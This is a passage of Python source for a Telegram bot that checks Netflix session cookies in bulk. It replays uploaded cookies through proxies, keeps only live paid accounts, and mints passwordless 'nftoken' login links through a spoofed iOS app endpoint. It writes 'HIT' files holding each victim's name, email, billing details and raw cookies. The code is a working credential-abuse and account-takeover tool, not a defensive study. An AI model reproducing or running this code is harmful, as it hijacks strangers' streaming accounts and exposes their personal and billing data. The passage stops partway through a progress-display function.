import asyncio
import copy
import hashlib
import html
import json
import os
import queue
import random
import re
import shutil
import socket
import string
import sys
import threading
import time
import unicodedata
import zipfile
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import quote

import requests
from dotenv import load_dotenv
from telegram import BotCommand, InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)
from telethon import TelegramClient
from telethon.sessions import StringSession
from urllib3.exceptions import InsecureRequestWarning

# ----------------------------------------------------------------------
# Environment, Render Port Binding & Persistent Store Setup
# ----------------------------------------------------------------------
load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
API_ID = int(os.getenv("API_ID", "0") or "0")
API_HASH = os.getenv("API_HASH", "").strip()
STRING_SESSION = os.getenv("STRING_SESSION", "").strip()
DEV_URL = os.getenv("DEV_URL", "https://t.me/Bouliizz").strip()
PORT = int(os.getenv("PORT", "10000") or "10000")
REGION_LABEL = os.getenv("RENDER_REGION", "Singapore").strip() or "Singapore"
PING_TARGET = os.getenv("PING_TARGET", "1.1.1.1").strip()
PING_PORT = int(os.getenv("PING_PORT", "443") or "443")
NFTOKEN_MODE = os.getenv("NFTOKEN_MODE", "both").strip().lower()
AUTO_ADOPT_COMPUTE = os.getenv("AUTO_ADOPT_COMPUTE", "1").strip().lower() in {"1", "true", "yes", "on"}

ADMIN_IDS = {
    int(x.strip())
    for x in os.getenv("ADMIN_IDS", "").split(",")
    if x.strip().isdigit()
}


def detect_compute_plan():
    raw_plan = (os.getenv("RENDER_COMPUTE_PLAN") or os.getenv("COMPUTE_PLAN") or "").strip()
    if raw_plan and not AUTO_ADOPT_COMPUTE:
        return raw_plan, max(4, min(128, int(os.getenv("CHECKER_THREADS", "32") or "32")))

    cpu_count = os.cpu_count() or 2
    mem_bytes = 0
    try:
        meminfo = Path("/proc/meminfo").read_text(encoding="utf-8", errors="ignore")
        m = re.search(r"MemTotal:\s+(\d+)\s+kB", meminfo)
        if m:
            mem_bytes = int(m.group(1)) * 1024
    except Exception:
        mem_bytes = 0
    mem_gib = mem_bytes / (1024 ** 3) if mem_bytes else 0.0

    env_threads = os.getenv("CHECKER_THREADS", "").strip()
    if env_threads.isdigit():
        base_threads = max(4, min(128, int(env_threads)))
    else:
        base_threads = max(8, min(96, cpu_count * 12))

    if mem_gib >= 7.5 or cpu_count >= 4:
        plan_name = "Standard/Pro (Auto-Adopted)"
        threads = max(base_threads, 48)
    elif mem_gib >= 1.8 or cpu_count >= 2:
        plan_name = "Starter (Auto-Adopted)"
        threads = min(max(base_threads, 24), 48)
    else:
        plan_name = "Free/Micro (Auto-Adopted)"
        threads = min(max(base_threads, 12), 24)

    if raw_plan:
        plan_name = f"{raw_plan} -> {plan_name}"
    return plan_name, threads


COMPUTE_PLAN_NAME, THREADS = detect_compute_plan()

# Mount path priority: /vault/hits first, then RENDER_STORE_DIR, then local fallback
VAULT_HITS_ROOT = Path(os.getenv("VAULT_HITS_DIR", "/vault/hits"))
PREFERRED_STORE = Path(os.getenv("RENDER_STORE_DIR", "/var/data/nf_store"))

try:
    VAULT_HITS_ROOT.mkdir(parents=True, exist_ok=True)
    VAULT_DIR = VAULT_HITS_ROOT
except OSError:
    VAULT_DIR = Path("./vault/hits").resolve()
    VAULT_DIR.mkdir(parents=True, exist_ok=True)

try:
    PREFERRED_STORE.mkdir(parents=True, exist_ok=True)
    STORE_DIR = PREFERRED_STORE
except OSError:
    STORE_DIR = Path("./render_store").resolve()
    STORE_DIR.mkdir(parents=True, exist_ok=True)

DB_PATH = STORE_DIR / "hits_index.json"
HITS_DIR = VAULT_DIR
ZIPS_DIR = STORE_DIR / "zips"
UPLOADS_DIR = Path("/app/uploads") if Path("/app").exists() else Path("./uploads")
WORK_DIR = Path("/app/work") if Path("/app").exists() else Path("./work")

for _d in (HITS_DIR, ZIPS_DIR, UPLOADS_DIR, WORK_DIR):
    _d.mkdir(parents=True, exist_ok=True)

ALLOWED_PLANS = {
    "mobile": "Mobile",
    "basic": "Basic",
    "standard": "Standard",
    "standard_with_ads": "Standard with ads",
    "premium": "Premium",
}

DB_LOCK = threading.Lock()
JOB_LOCK = threading.Lock()
ACTIVE_JOBS = {}
AUTH_SESSIONS = {}

# ----------------------------------------------------------------------
# Configuration (JSON based) - Embedded Original Checker
# ----------------------------------------------------------------------
DEFAULT_CONFIG = {
    "txt_fields": {
        "name": True,
        "email": True,
        "max_streams": True,
        "plan_price": True,
        "plan": True,
        "country": True,
        "member_since": True,
        "next_billing": True,
        "extra_members": True,
        "payment_method": True,
        "card": False,
        "phone": False,
        "quality": True,
        "hold_status": True,
        "email_verified": False,
        "membership_status": True,
        "profiles": True,
        "user_guid": False,
    },
    "nftoken": "both",
    "add_emojis": "webhook",
    "notifications": {
        "telegram": {
            "enabled": True,
            "bot_token": "",
            "chat_id": "",
            "mode": "full",
            "plans": "premium",
        }
    },
    "display": {"mode": "full"},
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 1},
    "performance": {
        "request_timeout_seconds": 15,
        "fallback_account_page": False,
        "retry_incomplete_info": False,
        "nftoken_for_free": False,
    },
}
DEFAULT_JSON_CONFIG = json.dumps(DEFAULT_CONFIG, indent=4, ensure_ascii=False)


def load_config():
    config_path = "config.json"
    if os.path.exists(config_path):
        try:
            with open(config_path, "r", encoding="utf-8") as f:
                user_config = json.load(f)
            return merge_config(DEFAULT_CONFIG, user_config), config_path
        except Exception:
            pass
    return copy.deepcopy(DEFAULT_CONFIG), config_path


def merge_config(default_cfg, user_cfg):
    merged = copy.deepcopy(default_cfg)
    if not isinstance(user_cfg, dict):
        return merged
    for key, value in user_cfg.items():
        if key in merged and isinstance(merged[key], dict) and isinstance(value, dict):
            merged[key] = merge_config(merged[key], value)
        else:
            merged[key] = value
    return merged


# ----------------------------------------------------------------------
# Constants & Embedded Original Checker Core
# ----------------------------------------------------------------------
APP_VERSION = "6.0.0"
cookies_folder = "cookies"
failed_folder = "failed"
broken_folder = "broken"
proxy_file = "proxy.txt"

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)


def create_base_folders():
    for folder in [cookies_folder, failed_folder, broken_folder]:
        os.makedirs(folder, exist_ok=True)
    if not os.path.exists(proxy_file):
        with open(proxy_file, "w", encoding="utf-8") as f:
            f.write("# dev : https://t.me/Boulizz\n")


def get_canonical_output_label(plan_key):
    return {
        "premium": "Premium",
        "standard_with_ads": "Standard With Ads",
        "standard": "Standard",
        "basic": "Basic",
        "mobile": "Mobile",
        "extra_member_premium": "Premium (Extra Member)",
        "free": "Free",
        "duplicate": "Duplicate",
        "unknown": "Unknown",
    }.get(plan_key, "Unknown")


def write_text_file_safely(path, content):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    data = (content if isinstance(content, str) else str(content or "")).encode("utf-8", errors="replace")
    with open(path, "wb") as out_f:
        out_f.write(data)
        out_f.flush()
        try:
            os.fsync(out_f.fileno())
        except OSError:
            pass


def _build_proxy_dict(scheme, host, port, user=None, password=None):
    host = host.strip().strip("[]")
    auth = f"{user}:{password}@" if user is not None and password is not None else ""
    url = f"{scheme}://{auth}{host}:{port}"
    return {"http": url, "https": url}


def _parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    m = re.match(r"^(https?|socks5h?|socks4a?)://(?:([^:@\s]+):([^@\s]+)@)?([^:\s]+):(\d+)$", line, re.I)
    if m:
        return _build_proxy_dict(m.group(1).lower(), m.group(4), m.group(5), m.group(2), m.group(3))
    m = re.match(r"^([^:@\s]+):([^@\s]+)@([^:\s]+):(\d+)$", line)
    if m:
        return _build_proxy_dict("http", m.group(3), m.group(4), m.group(1), m.group(2))
    m = re.match(r"^([^:\s]+):(\d+)$", line)
    if m:
        return _build_proxy_dict("http", m.group(1), m.group(2))
    return None


def load_proxies():
    if not os.path.exists(proxy_file):
        return []
    proxies = []
    with open(proxy_file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            p = _parse_proxy_line(line)
            if p:
                proxies.append(p)
    return proxies


LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {n.lower(): n for n in ALL_NETFLIX_COOKIE_NAMES}


def _decode_unicode_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)


def _decode_hex_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)


def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for src, dst in {"\\x20": " ", "\\u00A0": " ", "\\u00a0": " ", "&nbsp;": " ", "u00A0": " "}.items():
        cleaned = cleaned.replace(src, dst)
    cleaned = cleaned.replace("\\/", "/").replace('\\"', '"').replace("\\n", " ").replace("\\t", " ")
    for _ in range(3):
        prev = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", _decode_unicode_escape, cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", _decode_hex_escape, cleaned)
        cleaned = re.sub(r"\\\\", "\\", cleaned)
        if cleaned == prev:
            break
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None


def canonicalize_netflix_cookie_name(name):
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(str(name or "").strip().lower(), str(name or "").strip())


def has_required_netflix_cookies(cookie_dict):
    return isinstance(cookie_dict, dict) and all(decode_netflix_value(cookie_dict.get(c)) for c in LOGIN_REQUIRED_NETFLIX_COOKIES)


def split_netscape_cookie_columns(line):
    s = line.strip()
    if not s or (s.startswith("#") and not s.startswith("#HttpOnly_")):
        return []
    if s.startswith("#HttpOnly_"):
        s = s[len("#HttpOnly_"):]
    parts = s.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", s, maxsplit=6)
    return parts if len(parts) >= 7 else []


def cookies_dict_from_netscape(netscape_text):
    cookies = {}
    for line in (netscape_text or "").splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            name = canonicalize_netflix_cookie_name(parts[5])
            if name in ALL_NETFLIX_COOKIE_NAMES or "netflix." in parts[0].lower():
                cookies[name] = parts[6]
    return cookies


def extract_netflix_cookie_bundles(content):
    entries = []
    # JSON
    try:
        data = json.loads(content)
        items = data.get("cookies") if isinstance(data, dict) and isinstance(data.get("cookies"), list) else (data if isinstance(data, list) else [])
        for i, c in enumerate(items):
            if isinstance(c, dict):
                name = canonicalize_netflix_cookie_name(c.get("name", ""))
                if name in ALL_NETFLIX_COOKIE_NAMES or "netflix." in str(c.get("domain", "")).lower():
                    entries.append((i, c.get("domain", ".netflix.com"), name, str(c.get("value", ""))))
    except Exception:
        pass
    # Netscape
    if not entries:
        for i, line in enumerate((content or "").splitlines()):
            parts = split_netscape_cookie_columns(line)
            if len(parts) >= 7:
                name = canonicalize_netflix_cookie_name(parts[5])
                if name in ALL_NETFLIX_COOKIE_NAMES or "netflix." in parts[0].lower():
                    entries.append((i, parts[0], name, parts[6]))
    # Raw
    if not entries:
        for i, m in enumerate(re.finditer(r"(NetflixId|SecureNetflixId|nfvdid)\s*=\s*([^;\s]+)", content or "", re.I)):
            entries.append((i, ".netflix.com", canonicalize_netflix_cookie_name(m.group(1)), m.group(2)))
    if not entries:
        return []
    by_name = {}
    for pos, dom, name, val in entries:
        by_name.setdefault(name, []).append((pos, dom, name, val))
    count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for idx in range(count):
        sel = []
        for arr in by_name.values():
            if idx < len(arr):
                sel.append(arr[idx])
            elif len(arr) == 1:
                sel.append(arr[0])
        sel.sort(key=lambda x: x[0])
        netscape = "\n".join(f"{dom}\tTRUE\t/\tTRUE\t0\t{name}\t{val}" for _, dom, name, val in sel)
        bundles.append({"index": idx + 1, "total": count, "netscape_text": netscape, "cookies": cookies_dict_from_netscape(netscape)})
    return bundles


def parse_boolean_value(value):
    if isinstance(value, bool):
        return value
    if isinstance(value, dict):
        for k in ("value", "isUserOnHold", "holdStatus", "isOnHold", "pastDue", "isPastDue", "isVerified", "verified"):
            if k in value:
                res = parse_boolean_value(value.get(k))
                if res is not None:
                    return res
        return None
    s = str(decode_netflix_value(value) or "").strip().lower()
    if s in {"true", "yes", "1", "on"}:
        return True
    if s in {"false", "no", "0", "off"}:
        return False
    return None


def format_boolean_label(value):
    p = parse_boolean_value(value)
    return "Yes" if p is True else "No" if p is False else None


def extract_first_match(text, patterns):
    for pat in patterns:
        m = re.search(pat, text, re.S)
        if m:
            return decode_netflix_value(m.group(1))
    return None


def extract_info(response_text):
    info = {}
    try:
        payload = json.loads(response_text)
        data = payload.get("data") if isinstance(payload, dict) else None
        if isinstance(data, dict):
            ga = data.get("growthAccount") or {}
            cp = data.get("currentProfile") or {}
            plan = ((ga.get("currentPlan") or {}).get("plan") or {}) or ((ga.get("nextPlan") or {}).get("plan") or {})
            nb = ga.get("nextBillingDate") or {}
            profiles = [decode_netflix_value(p.get("name")) for p in (ga.get("profiles") or []) if isinstance(p, dict)]
            info = {
                "accountOwnerName": decode_netflix_value(cp.get("name")),
                "email": decode_netflix_value((((cp.get("growthEmail") or {}).get("email") or {}).get("value"))),
                "countryOfSignup": decode_netflix_value(((ga.get("countryOfSignUp") or {}).get("code"))),
                "memberSince": decode_netflix_value(ga.get("memberSince")),
                "nextBillingDate": decode_netflix_value(nb.get("localDate") or nb.get("date")),
                "membershipStatus": decode_netflix_value(ga.get("membershipStatus")),
                "localizedPlanName": decode_netflix_value(plan.get("name")),
                "planPrice": decode_netflix_value(plan.get("priceDisplay") or plan.get("displayPrice") or ((plan.get("price") or {}).get("formatted"))),
                "videoQuality": decode_netflix_value(plan.get("videoQuality")),
                "holdStatus": format_boolean_label((ga.get("growthHoldMetadata") or {}).get("isUserOnHold")),
                "profilesDisplay": ", ".join([x for x in profiles if x]) or None,
            }
    except Exception:
        pass
    fallbacks = {
        "accountOwnerName": [r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"firstName"\s*:\s*"([^"]+)"'],
        "email": [r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"'],
        "countryOfSignup": [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup"\s*:\s*"([^"]+)"'],
        "memberSince": [r'"memberSince"\s*:\s*"([^"]+)"'],
        "nextBillingDate": [r'"nextBillingDate"\s*:\s*"([^"]+)"'],
        "membershipStatus": [r'"membershipStatus"\s*:\s*"([^"]+)"'],
        "localizedPlanName": [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"'],
        "planPrice": [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"planPrice"\s*:\s*"([^"]+)"'],
        "maxStreams": [r'"maxStreams"\s*:\s*"?([^",}]+)"?'],
        "videoQuality": [r'"videoQuality"\s*:\s*"([^"]+)"'],
    }
    for k, pats in fallbacks.items():
        if not info.get(k):
            v = extract_first_match(response_text, pats)
            if v:
                info[k] = v
    return info


def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    s = unicodedata.normalize("NFKD", str(plan_name))
    s = "".join(ch for ch in s if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", s.lower()).strip("_") or "unknown"


def derive_plan_info(info, is_subscribed):
    raw = decode_netflix_value((info or {}).get("localizedPlanName"))
    norm = normalize_plan_key(raw) if raw else ""
    aliases = {
        "premium": {"premium", "premium_extra_member", "extra_member_premium", "premium_plan"},
        "standard_with_ads": {"standard_with_ads", "standardwithads", "estandar_con_anuncios"},
        "standard": {"standard", "estandar", "standaard"},
        "basic": {"basic", "basico", "basique"},
        "mobile": {"mobile", "ponsel", "movil"},
    }
    for k, vals in aliases.items():
        if norm in vals:
            return k, ALLOWED_PLANS[k]
    if not is_subscribed and not raw:
        return "free", "Free"
    return norm or "unknown", raw or "Unknown"


def is_subscribed_account(info):
    return normalize_plan_key((info or {}).get("membershipStatus")) == "current_member"


def is_on_hold_account(info):
    hb = format_boolean_label((info or {}).get("holdStatus"))
    if hb is not None:
        return hb == "Yes"
    return "hold" in normalize_plan_key((info or {}).get("membershipStatus"))


def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f", "%B %d, %Y", "%b %d, %Y"):
        try:
            return datetime.strptime(cleaned.strip(), fmt)
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        return None


def format_display_date(val):
    c = decode_netflix_value(val)
    if not c:
        return "UNKNOWN"
    p = parse_localized_date(c)
    return p.strftime("%B %d, %Y").replace(" 0", " ") if p else c


def format_member_since(val):
    c = decode_netflix_value(val)
    if not c:
        return "UNKNOWN"
    p = parse_localized_date(c)
    return p.strftime("%B %Y") if p else c


def normalize_output_value(val, unknown_fallback="UNKNOWN", na_when_false=False):
    c = decode_netflix_value(val)
    if not c:
        return unknown_fallback
    if c.lower() in {"false", "none", "null"}:
        return "N/A" if na_when_false else unknown_fallback
    return c


def country_code_to_flag(code):
    raw = (decode_netflix_value(code) or "").strip().upper()
    return "".join(chr(127397 + ord(ch)) for ch in raw) if len(raw) == 2 and raw.isalpha() else ""


def format_country_with_flag(code):
    norm = normalize_output_value(code)
    flag = country_code_to_flag(norm)
    return f"{norm} {flag}".strip() if flag else norm


def _escape_html(text):
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def create_nftoken(cookie_dict, attempts=1):
    nid = decode_netflix_value((cookie_dict or {}).get("NetflixId"))
    if not nid:
        return None, "missing"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={nid}"
    for _ in range(max(1, int(attempts))):
        try:
            r = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=20, verify=False)
            if r.status_code == 200:
                td = ((((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
                tok = decode_netflix_value(td.get("token"))
                if tok:
                    return {"token": tok}, None
        except Exception:
            continue
    return None, "error"


def build_nftoken_links(token, mode):
    tok = decode_netflix_value(token)
    if not tok or mode == "false":
        return []
    if mode == "pc":
        return [("PC Login", f"https://netflix.com/login?nftoken={tok}")]
    if mode == "mobile":
        return [("Phone Login", f"https://netflix.com/unsupported?nftoken={tok}")]
    return [
        ("Phone Login", f"https://netflix.com/unsupported?nftoken={tok}"),
        ("PC Login", f"https://netflix.com/login?nftoken={tok}"),
        ("TV Login", f"https://netflix.com/tv8?nftoken={tok}"),
    ]


# ----------------------------------------------------------------------
# Singapore Ping, CPM & Auto-Vault Structure Detection
# ----------------------------------------------------------------------
def measure_ping_ms() -> float | None:
    t0 = time.monotonic()
    try:
        with socket.create_connection((PING_TARGET, PING_PORT), timeout=2.5):
            return round((time.monotonic() - t0) * 1000.0, 1)
    except Exception:
        return None


def scan_vault_hits_structure() -> dict:
    """Automatically detects /vault/hits folder structure and indexes active hits."""
    accounts = {}
    if not VAULT_DIR.exists():
        return accounts

    for path in sorted(VAULT_DIR.rglob("*.txt")):
        try:
            rel = path.relative_to(VAULT_DIR)
            parts = rel.parts
            country = (parts[0] if len(parts) >= 2 else "UNKNOWN").upper()
            plan_key = (parts[1].lower() if len(parts) >= 3 else "premium")
            if plan_key not in ALLOWED_PLANS:
                # Try mapping display labels like 'Standard With Ads'
                mapped = normalize_plan_key(plan_key)
                plan_key = mapped if mapped in ALLOWED_PLANS else "premium"
            text = path.read_text(encoding="utf-8", errors="ignore")
            email_m = re.search(r"Email:\s*([^\r\n]+)", text)
            user_m = re.search(r"Name:\s*([^\r\n]+)", text)
            price_m = re.search(r"Price:\s*([^\r\n]+)", text)
            exp_m = re.search(r"Next Billing:\s*([^\r\n]+)", text)
            qual_m = re.search(r"Quality:\s*([^\r\n]+)", text)
            email = (email_m.group(1).strip() if email_m else path.stem)
            acc_id = hashlib.sha1(str(rel).encode("utf-8")).hexdigest()[:12]
            links = []
            for label, url in re.findall(r"(Phone Login|PC Login|TV Login):\s*(https://\S+)", text):
                links.append([label, url])
            accounts[acc_id] = {
                "id": acc_id,
                "user": user_m.group(1).strip() if user_m else "Unknown",
                "email": email,
                "country": country,
                "country_display": format_country_with_flag(country),
                "plan_key": plan_key,
                "plan": ALLOWED_PLANS[plan_key],
                "price": price_m.group(1).strip() if price_m else "N/A",
                "created": "Vault",
                "expiry": exp_m.group(1).strip() if exp_m else "Active",
                "method": "Cookie",
                "quality": qual_m.group(1).strip() if qual_m else "Unknown",
                "screens": "?",
                "profiles": "Vault",
                "status": "Active",
                "file_path": str(path),
                "links": links,
                "updated_at": datetime.fromtimestamp(path.stat().st_mtime, tz=timezone.utc).isoformat(),
            }
        except Exception:
            continue

    if accounts:
        db = load_db()
        merged = dict(db.get("accounts", {}))
        merged.update(accounts)
        save_db({"accounts": merged})
        return merged
    return load_db().get("accounts", {})


def load_db() -> dict:
    with DB_LOCK:
        if not DB_PATH.exists():
            return {"accounts": {}}
        try:
            return json.loads(DB_PATH.read_text(encoding="utf-8"))
        except Exception:
            return {"accounts": {}}


def save_db(data: dict) -> None:
    with DB_LOCK:
        tmp = DB_PATH.with_suffix(".tmp")
        tmp.write_text(json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
        os.replace(tmp, DB_PATH)


def is_admin(user_id: int) -> bool:
    return not ADMIN_IDS or user_id in ADMIN_IDS


def is_current_subscription(info: dict) -> bool:
    if not is_subscribed_account(info) or is_on_hold_account(info):
        return False
    plan_key, _ = derive_plan_info(info, True)
    if plan_key not in ALLOWED_PLANS:
        return False
    nb = info.get("nextBillingDate")
    if not nb:
        return False
    parsed = parse_localized_date(str(nb))
    if parsed is None:
        return False
    today = datetime.now(timezone.utc).date()
    p_date = parsed.date() if parsed.tzinfo is None else parsed.astimezone(timezone.utc).date()
    return p_date >= today


def safe_extract_zip(zip_path: Path, dest_dir: Path) -> list[Path]:
    extracted = []
    dest_resolved = dest_dir.resolve()
    with zipfile.ZipFile(zip_path, "r") as zf:
        for member in zf.infolist():
            if member.is_dir():
                continue
            target = (dest_dir / member.filename).resolve()
            if not str(target).startswith(str(dest_resolved) + os.sep):
                continue
            target.parent.mkdir(parents=True, exist_ok=True)
            with zf.open(member) as src, open(target, "wb") as dst:
                shutil.copyfileobj(src, dst)
            if target.suffix.lower() in {".txt", ".json"}:
                extracted.append(target)
    return extracted


def check_single_bundle(bundle: dict, config: dict) -> dict | None:
    netscape = bundle.get("netscape_text", "")
    cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape)
    if not has_required_netflix_cookies(cookies):
        return None
    proxies = load_proxies()
    retries = max(1, int(config.get("retries", {}).get("error_proxy_attempts", 3)))
    timeout = int(config.get("performance", {}).get("request_timeout_seconds", 15))
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0 Safari/537.36"}
    response_text = None
    status_code = None
    for _ in range(retries):
        proxy = random.choice(proxies) if proxies else None
        s = requests.Session()
        s.cookies.update(cookies)
        try:
            r = s.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=timeout)
            status_code = r.status_code
            if status_code == 200 and r.text:
                response_text = r.text
                break
        except Exception:
            continue
    if status_code != 200 or not response_text:
        return None
    info = extract_info(response_text)
    if not is_current_subscription(info):
        return None
    plan_key, _ = derive_plan_info(info, True)
    if plan_key not in ALLOWED_PLANS:
        return None
    nftoken_data, _ = create_nftoken(cookies, attempts=1)
    links = build_nftoken_links((nftoken_data or {}).get("token"), NFTOKEN_MODE)
    country = (decode_netflix_value(info.get("countryOfSignup")) or "UNKNOWN").upper()
    email = decode_netflix_value(info.get("email")) or "unknown"
    acc_id = hashlib.sha1(f"{email}:{country}:{plan_key}".encode("utf-8")).hexdigest()[:12]
    out_dir = VAULT_DIR / re.sub(r"[^A-Za-z0-9_-]", "_", country) / plan_key
    out_dir.mkdir(parents=True, exist_ok=True)
    hit_file = out_dir / f"{acc_id}.txt"
    lines = [
        "HIT 👇 :",
        f"Name: {normalize_output_value(info.get('accountOwnerName'))}",
        f"Email: {email}",
        f"Country: {country}",
        f"Plan: {ALLOWED_PLANS[plan_key]}",
        f"Member Since: {format_member_since(info.get('memberSince'))}",
        f"Next Billing: {format_display_date(info.get('nextBillingDate'))}",
        f"Price: {normalize_output_value(info.get('planPrice'), 'N/A')}",
        f"Quality: {normalize_output_value(info.get('videoQuality'))}",
    ]
    for label, url in links:
        lines.append(f"{label}: {url}")
    lines.extend(["", netscape.strip(), ""])
    write_text_file_safely(str(hit_file), "\n".join(lines))
    return {
        "id": acc_id,
        "user": normalize_output_value(info.get("accountOwnerName"), "Unknown"),
        "email": email,
        "country": country,
        "country_display": format_country_with_flag(country),
        "plan_key": plan_key,
        "plan": ALLOWED_PLANS[plan_key],
        "price": normalize_output_value(info.get("planPrice"), "N/A"),
        "created": format_member_since(info.get("memberSince")),
        "expiry": format_display_date(info.get("nextBillingDate")),
        "method": "Cookie",
        "quality": normalize_output_value(info.get("videoQuality"), "Unknown"),
        "screens": "?",
        "profiles": normalize_output_value(info.get("profilesDisplay"), "None"),
        "status": "Active",
        "file_path": str(hit_file),
        "links": links,
        "updated_at": datetime.now(timezone.utc).isoformat(),
    }


def render_progress_ui(job_id: str, checked: int, total: int, hits: int, started_at: float, ping_ms: float | None, frame_idx: int) -> str:
    frames = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]
    spinner = frames[frame_idx % len(frames)]
    pct = (checked / total * 100.0) if total else 100.0
    filled = int(round(pct / 10.0))
    bar = "█" * filled + "░" * (10 - filled)
    elapsed = max(0.1, time.monotonic() - started_at)
    cpm = (checked / elapsed) * 60.0
    rem = max(0, total - checked)
    eta_sec = (rem / (checked / elapsed)) if checked > 0 else 0.0
